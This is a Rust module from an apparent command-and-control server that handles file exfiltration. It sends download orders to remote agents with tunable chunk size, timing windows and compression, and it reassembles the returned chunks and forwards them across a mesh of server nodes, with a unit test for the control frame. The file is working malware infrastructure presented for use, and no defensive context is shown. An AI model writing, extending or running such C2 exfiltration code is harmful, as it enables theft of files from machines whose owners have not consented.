//! Download (exfiltration) wiring: jobs are created by the admin channel,
//! the request travels to the agent as a control frame, and the resulting
//! chunk frames are reassembled into the downloads directory.

use std::sync::Arc;

use c2_download::{DownloadInfo, DownloadParams};
use c2_protocol::b64_decode;
use serde_json::{json, Value};

use crate::AppState;

/// Creates a job and queues the control frame for the agent.
pub fn request(state: &AppState, agent: &str, path: &str, params: DownloadParams) -> DownloadInfo {
    let info = state.downloads.create(agent, path);
    tracing::info!(agent = %agent, download = info.id, path = %path, "download requested");
    let frame = json!({
        "type": "download",
        "id": info.id,
        "path": info.path,
        "chunkSize": params.chunk_size,
        "intervalMs": params.interval_ms,
        "windowMs": params.window_ms,
        "compressLevel": params.compress_level,
        "compressBlock": params.compress_block,
        "compressDelayMs": params.compress_delay_ms,
    });
    state.registry.enqueue_control(agent, frame.to_string());
    info
}

fn finalize_later(store: Arc<c2_download::DownloadStore>, id: u64) {
    tokio::task::spawn_blocking(move || match store.finalize(id) {
        // Duplicate triggers (last chunk plus dl-end) also return Ok; only the
        // pass that actually wrote the file is worth a line.
        Ok(info) if info.state == c2_download::DownloadState::Done => {
            if info.saved_path.is_some() {
                tracing::info!(
                    download = id,
                    agent = %info.agent,
                    bytes = ?info.original_size,
                    saved = ?info.saved_path,
                    "download finished"
                );
            }
        }
        Ok(_) => {}
        Err(error) => tracing::warn!(download = id, error = %error, "download failed"),
    });
}

/// Handles an agent frame that belongs to the download subsystem.
/// Returns `true` when the frame was consumed.
pub fn route_frame(state: &AppState, agent: &str, value: &Value) -> bool {
    let kind = value.get("type").and_then(Value::as_str).unwrap_or("");
    if !matches!(kind, "dl-begin" | "dl-chunk" | "dl-end" | "dl-error") {
        return false;
    }
    let Some(id) = value.get("id").and_then(Value::as_u64) else {
        return true;
    };
    let owned = state
        .downloads
        .get(id)
        .map(|info| info.agent == agent)
        .unwrap_or(false);
    if !owned {
        // A helper node in the mesh: this chunk stream belongs to the head
        // node that created the job, so forward it there.
        if let Some(head) = value.get("head").and_then(Value::as_str) {
            if let Some(mesh) = state.mesh.lock().expect("mesh").clone() {
                if head != mesh.node {
                    let mut frame = value.clone();
                    frame["agent"] = serde_json::json!(agent);
                    let forwarded = mesh.send(
                        head,
                        serde_json::json!({ "type": "download-part", "frame": frame }),
                    );
                    tracing::debug!(download = id, head, forwarded, "download part forwarded");
                }
            }
        }
        return true;
    }

    match kind {
        "dl-begin" => {
            let name = value
                .get("name")
                .and_then(Value::as_str)
                .unwrap_or("download.bin");
            let size = value.get("size").and_then(Value::as_u64).unwrap_or(0);
            let compressed = value.get("compressed").and_then(Value::as_u64).unwrap_or(0);
            let sha256 = value.get("sha256").and_then(Value::as_str).unwrap_or("");
            let blake3 = value.get("blake3").and_then(Value::as_str).unwrap_or("");
            let hashes: Vec<String> = value
                .get("hashes")
                .and_then(Value::as_array)
                .map(|items| {
                    items
                        .iter()
                        .filter_map(Value::as_str)
                        .map(str::to_string)
                        .collect()
                })
                .unwrap_or_default();
            let chunks = value
                .get("chunks")
                .and_then(Value::as_u64)
                .unwrap_or(0)
                .min(1_000_000) as usize;
            state
                .downloads
                .begin(id, name, size, compressed, sha256, blake3, chunks, hashes);
        }
        "dl-chunk" => {
            let Some(seq) = value.get("seq").and_then(Value::as_u64) else {
                return true;
            };
            let Some(data) = value
                .get("data")
                .and_then(Value::as_str)
                .and_then(b64_decode)
            else {
                return true;
            };
            if let Ok(true) = state.downloads.chunk(id, seq as usize, data) {
                finalize_later(state.downloads.clone(), id);
            }
        }
        "dl-end" => {
            finalize_later(state.downloads.clone(), id);
            // A stripe can finish first; give the other node's parts a grace
            // period before calling the transfer incomplete.
            let store = state.downloads.clone();
            tokio::spawn(async move {
                tokio::time::sleep(std::time::Duration::from_secs(15)).await;
                if let Some(info) = store.get(id) {
                    if info.state == c2_download::DownloadState::Receiving
                        && info.chunks_received < info.chunks_total
                    {
                        let _ = store.fail(
                            id,
                            &format!(
                                "incomplete {}/{} chunks",
                                info.chunks_received, info.chunks_total
                            ),
                        );
                    }
                }
            });
        }
        "dl-error" => {
            let error = value
                .get("error")
                .and_then(Value::as_str)
                .unwrap_or("agent-error");
            state.downloads.fail(id, error);
        }
        _ => {}
    }
    true
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::Arc;

    fn state(dir: &std::path::Path) -> AppState {
        AppState::with_downloads(
            "t".into(),
            Arc::new(crate::admin_auth::AuthorizedKeys::empty()),
            dir.to_path_buf(),
            dir.join("c2.db"),
            crate::StorePaths {
                sessions: dir.join("sessions.redb"),
                identities: dir.join("identities.redb"),
                noise_key: dir.join("server.key"),
            },
            "test",
        )
    }

    #[test]
    fn request_queues_control_frame_with_params() {
        let dir = std::env::temp_dir().join(format!("c2-dlreq-{}", std::process::id()));
        let state = state(&dir);
        let params = DownloadParams {
            chunk_size: 16,
            interval_ms: 0,
            window_ms: 0,
            compress_level: 3,
            compress_block: 1024,
            compress_delay_ms: 0,
        };
        let info = request(&state, "a1", "C:\\tmp\\x.txt", params);
        let frames = state.registry.take_control("a1");
        assert_eq!(frames.len(), 1);
        let value: Value = serde_json::from_str(&frames[0]).expect("json");
        assert_eq!(value["type"], "download");
        assert_eq!(value["id"], info.id);
        assert_eq!(value["chunkSize"], 16);
        assert_eq!(value["compressLevel"], 3);
        let _ = std::fs::remove_dir_all(dir);
    }
}
